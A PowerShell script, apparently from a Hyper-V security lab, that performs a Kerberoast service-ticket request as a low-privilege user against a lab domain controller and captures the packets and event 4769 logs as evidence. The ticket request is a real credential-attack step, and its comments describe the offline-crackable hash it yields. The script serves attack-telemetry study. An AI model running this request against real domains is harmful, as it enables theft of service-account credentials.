<#
  Captures a real Kerberoast from the WS01 foothold against the DC01 KDC, hands-off.

  Trigger: on WS01, as an ordinary domain user (alice - no admin rights), request a service ticket for the
  SPN MSSQLSvc/svc-sql.corp.lab:1433 via .NET (KerberosRequestorSecurityToken). The KDC returns a TGS-REP
  whose ticket is locked with svc-sql's own key (RC4-HMAC) - an offline-crackable $krb5tgs$23$ hash. The
  attacker never touches the service itself; it only asks the KDC. On the wire: AS (alice signs in) then the
  TGS-REQ / TGS-REP for the SPN.

  Captured with pktmon on WS01 (primary) and DC01 (cross-check). Output to captures\<Name>\ (gitignored):
    ws01.pcapng, dc01.pcapng, dc01-events.xml (4769 for the SPN, ticket etype 0x17), capture.json.

  Run Setup-RedTeamTargets.ps1 once first. Then:  .\Capture-Kerberoast.ps1 [-Name kerberoast]
#>
param([string]$Name = 'kerberoast', [string]$Spn = 'MSSQLSvc/svc-sql.corp.lab:1433', [string]$Svc = 'svc-sql')
$ErrorActionPreference = 'Stop'
Import-Module "$PSScriptRoot\Lab.psm1" -Force

$guest = Import-Clixml "$HOME\lab-guest.cred"
$da    = New-Object pscredential ('CORP\Administrator', $guest.Password)
$alice = Import-Clixml "$HOME\lab-alice.cred"
$out   = Join-Path (Split-Path $PSScriptRoot) "captures\$Name"
New-Item -ItemType Directory -Force $out | Out-Null
$spn   = $Spn

$pktStart = {
  param($file)
  New-Item -ItemType Directory -Force C:\cap | Out-Null
  pktmon stop 2>$null | Out-Null
  pktmon filter remove | Out-Null
  Remove-Item "C:\cap\$file.*" -ErrorAction SilentlyContinue
  pktmon start --capture --comp nics --pkt-size 0 -f "C:\cap\$file.etl" | Out-Null
  "pktmon capturing on $env:COMPUTERNAME"
}
$pktStop = {
  param($file)
  pktmon stop | Out-Null
  pktmon etl2pcap "C:\cap\$file.etl" -o "C:\cap\$file.pcapng" | Out-Null
  "pktmon stopped on $env:COMPUTERNAME, $((Get-Item "C:\cap\$file.pcapng").Length) bytes"
}

# 1. Clean WS01 Kerberos state (as alice), start captures on both.
Invoke-Command -VMName WS01 -Credential $alice -ScriptBlock {
  klist purge | Out-Null; ipconfig /flushdns | Out-Null
  "WS01 tickets cleared for $env:USERNAME"
} | ForEach-Object { Write-Log $_ }
Invoke-Command -VMName DC01 -Credential $da -ScriptBlock $pktStart -ArgumentList 'dc01' | ForEach-Object { Write-Log $_ }
Invoke-Command -VMName WS01 -Credential $da -ScriptBlock $pktStart -ArgumentList 'ws01' | ForEach-Object { Write-Log $_ }
$t0 = (Get-Date).ToUniversalTime()
Start-Sleep 2

# 2. The trigger: as alice, request the service ticket for the SPN (pulls svc-sql's roastable ticket).
$res = Invoke-Command -VMName WS01 -Credential $alice -ScriptBlock {
  param($spn)
  Add-Type -AssemblyName System.IdentityModel
  $tok = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken($spn)
  klist | Out-String
} -ArgumentList $spn
Write-Log "WS01 (alice) requested $spn"
Start-Sleep 3

# 3. Stop captures, collect evidence.
Invoke-Command -VMName WS01 -Credential $da -ScriptBlock $pktStop -ArgumentList 'ws01' | ForEach-Object { Write-Log $_ }
Invoke-Command -VMName DC01 -Credential $da -ScriptBlock $pktStop -ArgumentList 'dc01' | ForEach-Object { Write-Log $_ }

$s = New-PSSession -VMName WS01 -Credential $da
Copy-Item -FromSession $s 'C:\cap\ws01.pcapng' -Destination "$out\ws01.pcapng" -Force
$osWs = Invoke-Command -Session $s { $o = Get-CimInstance Win32_OperatingSystem; "$($o.Caption) build $($o.BuildNumber).$((Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').UBR)" }
Remove-PSSession $s
$s = New-PSSession -VMName DC01 -Credential $da
Copy-Item -FromSession $s 'C:\cap\dc01.pcapng' -Destination "$out\dc01.pcapng" -Force
$events = Invoke-Command -Session $s -ScriptBlock {
  param($since, $svc)
  Get-WinEvent -FilterHashtable @{ LogName = 'Security'; Id = 4769; StartTime = $since.ToLocalTime() } -ErrorAction SilentlyContinue |
    Where-Object { $_.Message -match $svc } | ForEach-Object { $_.ToXml() }
} -ArgumentList $t0, $Svc
$osDc = Invoke-Command -Session $s { $o = Get-CimInstance Win32_OperatingSystem; "$($o.Caption) build $($o.BuildNumber).$((Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').UBR)" }
Remove-PSSession $s
"<Events>$($events -join '')</Events>" | Set-Content "$out\dc01-events.xml" -Encoding utf8

[ordered]@{
  name = $Name; capturedUtc = $t0.ToString('o')
  trigger = "WS01 (alice): request service ticket for $spn, then crack it offline"
  ws01 = [string]$osWs; dc01 = [string]$osDc; dcEvents = @($events).Count
} | ConvertTo-Json | Set-Content "$out\capture.json" -Encoding utf8
Write-Log "Saved to $out ($(@($events).Count) DC 4769 events for $Svc)"
